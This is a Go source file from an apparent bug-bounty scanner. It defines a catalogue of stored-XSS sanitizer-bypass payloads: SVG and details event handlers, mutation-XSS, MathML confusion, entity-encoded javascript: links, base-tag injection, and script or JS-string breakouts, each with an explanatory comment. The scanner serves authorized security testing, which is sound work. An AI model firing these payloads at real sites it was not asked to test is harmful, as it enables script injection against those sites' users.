package storedxss

import (
	"fmt"
	"strings"

	"bbtool/internal/modules/xssverify"
)

// jsMarker is the harmless, distinctive JS "statement" every JS-context
// technique's static confirm() (storedJSConfirmed) searches for --
// shaped like a real function call (matching the surrounding statement
// style) but never actually invoked: deriveExecPayload always
// substitutes it for xssverify.ExecutionScriptJS before any real
// browser ever loads the page. Hyphens are stripped from marker (this
// package's own randomMarker() returns "bbtool-stored-XXXXXX") purely
// so the call reads as a plausible identifier -- irrelevant to
// correctness either way, since the raw text is never actually
// executed as written, only ever matched/replaced as a string.
func jsMarker(marker string) string {
	return "bbtoolxss" + strings.ReplaceAll(marker, "-", "") + "()"
}

// sanitizerBypassTechnique is one well-documented, real-world HTML
// sanitizer/mutation-XSS (mXSS) bypass construct. build embeds a
// unique per-run marker into the technique's payload so a verbatim
// match in a later response is unambiguous proof this exact
// construct -- not just "any unescaped input" -- survived whatever
// sanitizer the target runs.
type sanitizerBypassTechnique struct {
	name      string
	reference string
	build     func(marker string) string
	// skipCommentStrip is true for a technique whose OWN payload text
	// legitimately contains "<!--"/"-->" sequences that the generic
	// HTML-comment-stripping pass (stripNonExecutableRegions) would
	// otherwise mistake for real comment content and delete -- along
	// with the payload's own execution-relevant part -- before the
	// match check ever runs. Found live: the malformed-comment
	// technique below was previously always dead code for exactly this
	// reason (its own "<!-->...-->" shape is entirely consumed by the
	// generic strip's lazy ".*?-->" match starting from its own
	// leading "<!--"), regardless of whether the target was actually
	// vulnerable.
	skipCommentStrip bool

	// scriptContextBreakout is true for a technique whose payload is
	// PREFIXED with "</script>" specifically to close a still-open
	// <script> block the stored value lands inside -- see
	// storedConfirmedScriptContextBreakout's doc comment for why this
	// needs its own confirmation path (the prefix is designed to be
	// CONSUMED by the generic script-stripping pass, so checking the
	// whole payload verbatim would never match even in the genuinely
	// vulnerable case).
	scriptContextBreakout bool

	// requireExecProof is true for a JS-context breakout technique
	// (single/double-quote breakout, backslash-prepended bypass) whose
	// confirmation (storedJSConfirmed) is a deliberately WEAK, purely
	// textual substring check -- it cannot tell whether the surrounding
	// quote character actually matches the template's own (a double-
	// quote-breakout payload can sit completely inertly inside a
	// single-quoted string, or an escaped "\'" can still contain the
	// un-prefixed payload as a raw substring) -- see
	// reflectedxss.jsConfirm's identical reasoning. A technique with
	// this set NEVER produces a finding unless xssverify independently
	// observed the swapped-in execution probe actually run -- see
	// submitAndCheck's own handling of this flag.
	requireExecProof bool

	// baseTagInjection marks a technique whose surviving construct is a
	// real, unescaped but NON-EXECUTING structural HTML injection (a
	// stored <base href> tag): it is a genuine sanitizer gap worth
	// fixing, but it runs no script by itself, so the generic loop grades
	// it as a low-severity "HTML/base-tag injection" finding -- never as
	// XSS and never Exploited:true -- unless separately demonstrated
	// impact ever exists. See Test's own generic-loop handling.
	baseTagInjection bool

	// entityEncodedScheme marks the entity-encoded javascript: anchor
	// technique: its surviving construct is a real, one-click-exploitable
	// <a href> whose scheme only a real browser (not the sanitizer) ever
	// decodes, so -- exactly like linkscheme.go's unrestricted-link-scheme
	// technique -- it is routed through the ConfirmAnchorClick execution
	// path (anchorClickExecVerify) and stays Exploited:false unless a
	// simulated real victim click actually fires it. build embeds this
	// attempt's own ExecutionScriptJS flag so that click check has
	// something real to observe.
	entityEncodedScheme bool
}

// sanitizerBypassPayloads covers technique families that a naive
// "strip <script> and known event-handler attributes off an
// allowlist" sanitizer commonly misses -- each one only matters
// against a field that already showed SOME sanitization (the baseline
// bare-tag marker in Test got escaped/stripped); a field with none at
// all is already fully proven by that baseline check.
//
// HackerOne report #988272 (Basecamp, "stored XSS in hey.com message
// content", via the message[content] parameter when forwarding an
// email or saving it as a draft) is a real, disclosed instance of
// this exact bug shape: a working HTML sanitizer with a bypass.
var sanitizerBypassPayloads = []sanitizerBypassTechnique{
	{
		name:      "SVG <animate> event-handler",
		reference: "SVG animation elements (animate/set) fire their own event handlers (onbegin/onend/onrepeat) without needing <script> -- allowlist-based sanitizers that only strip onerror/onload/onclick on the usual tags commonly miss these.",
		build: func(marker string) string {
			return `<svg><animate onbegin="alert('` + marker + `')" attributeName="x" dur="1s" repeatCount="1"></animate></svg>`
		},
	},
	{
		name:      "details/ontoggle event-handler",
		reference: "<details ontoggle=...> fires immediately when the element is parsed open, with no script tag and no user interaction -- a handler name sanitizer allowlists built around older HTML often don't cover.",
		build: func(marker string) string {
			return `<details open ontoggle="alert('` + marker + `')"></details>`
		},
	},
	{
		name:      "marquee/onstart event-handler",
		reference: "<marquee onstart=...> fires as soon as the (still widely-supported) marquee element starts animating -- another event-handler attribute outside the common onerror/onload/onclick allowlist.",
		build: func(marker string) string {
			return `<marquee onstart="alert('` + marker + `')"></marquee>`
		},
	},
	{
		name:      "noscript/title mutation-XSS (mXSS)",
		reference: "Classic mXSS: a sanitizer that parses this with scripting enabled sees an inert <noscript> block with a harmless title attribute; a real browser (scripting enabled) parses </noscript> inside the attribute value as closing the tag early, turning the rest into a live, unsanitized <img onerror> -- the sanitizer and the renderer disagree about what the markup even means.",
		build: func(marker string) string {
			return `<noscript><p title="</noscript><img src=x onerror=alert('` + marker + `')>"></p></noscript>`
		},
	},
	{
		name:      "malformed-comment parser differential",
		reference: "libxml2/Nokogiri-style HTML parsers (common in Ruby/Rails sanitizers) and browsers have historically disagreed on where a malformed comment like <!--> actually ends, letting real markup that follows it slip through as if it were still inside the (to the sanitizer) still-open comment.",
		build: func(marker string) string {
			return `<!--><img src=x onerror="alert('` + marker + `')">-->`
		},
		skipCommentStrip: true,
	},
	{
		name:      "MathML namespace confusion",
		reference: "<math> switches the parser into the MathML namespace; a sanitizer's allowlist built for the (X)HTML namespace can fail to recognize a <script> nested inside it as the same dangerous element it would have stripped in the HTML namespace.",
		build: func(marker string) string {
			return `<math><mtext></mtext><script>alert('` + marker + `')</script></math>`
		},
	},
	{
		name:      "HTML-entity-encoded javascript: scheme",
		reference: "HTML numeric character references inside an attribute VALUE are decoded by the browser during attribute parsing -- \"jav&#97;script:\" is read by a real browser exactly the same as \"javascript:\" -- but a sanitizer that blocks the literal substring \"javascript:\" against the RAW, not-yet-entity-decoded text never recognizes the encoded form as the same dangerous scheme. Real-world instance: HackerOne #982291 (HEY.com/Basecamp stored XSS) used the same class of trick -- an encoded construct that confuses a sanitizer's own parsing/matching logic while the browser still resolves it to the real, dangerous construct -- there via CSS/octal-style character escaping in a style attribute; generalized here to the well-documented, more broadly-applicable entity-encoded-scheme variant.",
		build: func(marker string) string {
			// Embed this attempt's own ExecutionScriptJS flag (no quotes,
			// marker-derived name) INSIDE the entity-encoded scheme so the
			// surviving anchor is both the structural proof AND a real,
			// click-executable probe ConfirmAnchorClick can observe fire --
			// the exact same contract linkscheme.go's javascript: anchors use.
			return `<a href="jav&#97;script:` + xssverify.ExecutionScriptJS(marker) + `">` + marker + `</a>`
		},
		entityEncodedScheme: true,
	},
	{
		name:      "base-tag injection",
		reference: "A stored <base href=...> tag rewrites the BASE URL every subsequent relative link/script/stylesheet reference on the page resolves against -- most HTML sanitizers allowlist <base> (it looks like harmless document metadata, not an executable element) and so never strip or neutralize it, even though it lets an attacker silently redirect a page's own already-trusted-looking relative resource paths (a login form's action=\"submit.php\", a script src=\"app.js\") to an attacker-controlled origin -- CSP's default-src/script-src alone does not block a bare <base> tag unless base-uri is separately restricted, so this survives even on a page with an otherwise reasonable CSP.",
		build: func(marker string) string {
			return `<base href="https://bbtool-basehijack-` + marker + `.invalid/">`
		},
		baseTagInjection: true,
	},
	{
		name:      "script-context breakout",
		reference: "A value stored and later rendered inside a <script> block's JS-string-literal context (e.g. var x = \"VALUE\";), only HTML-escaped (or not escaped at all) rather than JS-string-escaped, lets the stored value close the string/expression AND the enclosing </script> tag itself, injecting a brand-new element that renders independently outside the script block. Real-world instance: HackerOne #840759/#846338 (both reflected, but the identical storage-and-render-into-a-script-block shape applies just as well to stored content).",
		build: func(marker string) string {
			return "</script><" + marker + ">"
		},
		scriptContextBreakout: true,
	},

	// ---- JS-string-context breakout techniques (PortSwigger Web
	// Security Academy "Stored XSS into onclick event with angle
	// brackets and double quotes HTML-encoded and single quotes and
	// backslash escaped") ----
	//
	// Targets a value stored and later rendered inside an EXISTING
	// event-handler attribute's own JS body (onclick="doSomething('
	// VALUE')") or a <script> block's string literal -- where no HTML
	// tag or angle bracket is ever involved at all, so every technique
	// above (which all rely on real markup/angle brackets surviving
	// unescaped) can never confirm anything here even when the sink is
	// genuinely vulnerable.
	{
		name:      "JS string context, single-quote breakout",
		reference: "A value rendered inside an existing single-quoted JS string (an onclick=\"...('VALUE')\" handler, or a <script> block's own var x = 'VALUE';) that HTML-encodes angle brackets/quotes-as-HTML-entities but never JS-escapes the string's own delimiter lets a bare \"'\" close the string and inject fresh, executable JS.",
		build: func(marker string) string {
			return `';` + jsMarker(marker) + `;//`
		},
		requireExecProof: true,
	},
	{
		name:      "JS string context, double-quote breakout",
		reference: "Same as the single-quote variant, for a double-quoted JS string delimiter.",
		build: func(marker string) string {
			return `";` + jsMarker(marker) + `;//`
		},
		requireExecProof: true,
	},
	{
		name:      "JS string context, backslash-prepended single-quote bypass",
		reference: "Real PortSwigger-taught bypass for a naive escaper that turns a bare \"'\" into \"\\'\" via simple find-replace: prepending the payload's OWN backslash makes that escaping produce two consecutive backslashes (one literal backslash in JS) immediately before the now-UNescaped quote, which still closes the string exactly as if no escaping had happened at all.",
		build: func(marker string) string {
			return `\';` + jsMarker(marker) + `;//`
		},
		requireExecProof: true,
	},
	{
		name:      "JS string context, backslash-prepended double-quote bypass",
		reference: "Same bypass as the single-quote variant, for a double-quoted JS string delimiter.",
		build: func(marker string) string {
			return `\";` + jsMarker(marker) + `;//`
		},
		requireExecProof: true,
	},
	{
		name:      "JS template-literal interpolation",
		reference: "A value rendered inside an EXISTING backtick template literal (`Hello, VALUE`) needs no quote-breakout at all -- \"${...}\" alone is live JS interpolation if the value lands there unescaped.",
		build: func(marker string) string {
			return "${" + jsMarker(marker) + "}"
		},
		requireExecProof: true,
	},

	// Found live (2026-09-24): the four string-breakout techniques above
	// assume a STATEMENT-shaped context (var x = 'VALUE';) -- a value
	// sitting inside a FUNCTION-CALL argument instead
	// (onclick="doSomething('VALUE')", a real, common event-handler
	// shape) needs its enclosing "(" closed too, or the injected code
	// is a syntax error (an unclosed call) that a real browser correctly
	// refuses to run.
	{
		name:      "JS function-call-argument context, single-quote breakout",
		reference: "Same reasoning as the plain single-quote-breakout technique, for a value sitting inside a function call's own argument list rather than a bare statement.",
		build: func(marker string) string {
			return `');` + jsMarker(marker) + `;//`
		},
		requireExecProof: true,
	},
	{
		name:      "JS function-call-argument context, double-quote breakout",
		reference: "Double-quoted sibling of the above.",
		build: func(marker string) string {
			return `");` + jsMarker(marker) + `;//`
		},
		requireExecProof: true,
	},
	{
		name:      "JS function-call-argument context, backslash-prepended single-quote bypass",
		reference: "Backslash-prepended escaper bypass, for a value sitting inside a function call's own argument list rather than a bare statement.",
		build: func(marker string) string {
			return `\');` + jsMarker(marker) + `;//`
		},
		requireExecProof: true,
	},
	{
		name:      "JS function-call-argument context, backslash-prepended double-quote bypass",
		reference: "Double-quoted sibling of the above.",
		build: func(marker string) string {
			return `\");` + jsMarker(marker) + `;//`
		},
		requireExecProof: true,
	},

	// PortSwigger Web Security Academy: "Reflected/Stored XSS into HTML
	// context with most tags and attributes blocked" / "...all tags
	// blocked except custom ones". Not requireExecProof -- like the
	// SVG/details/marquee techniques above, storedConfirmed's own
	// bracket/attribute-position walking is already mechanically strong
	// proof on its own once this exact, complete tag survives unescaped.
	{
		name:      "custom-element autofocus/onfocus",
		reference: "A hyphenated custom-element tag name survives an allowlist filter built around known real tag names (nothing to allowlist against -- the name is synthesized fresh per run) while still parsing as a real, focusable element in any browser; autofocus + tabindex=\"1\" fires onfocus automatically on page load, per the HTML Living Standard (autofocus works on ANY focusable element, not just form controls) -- no click/interaction needed.",
		build: func(marker string) string {
			return fmt.Sprintf(`<bbtool-stored-tag-%s tabindex="1" onfocus="%s" autofocus>`, marker, jsMarker(marker))
		},
	},
}
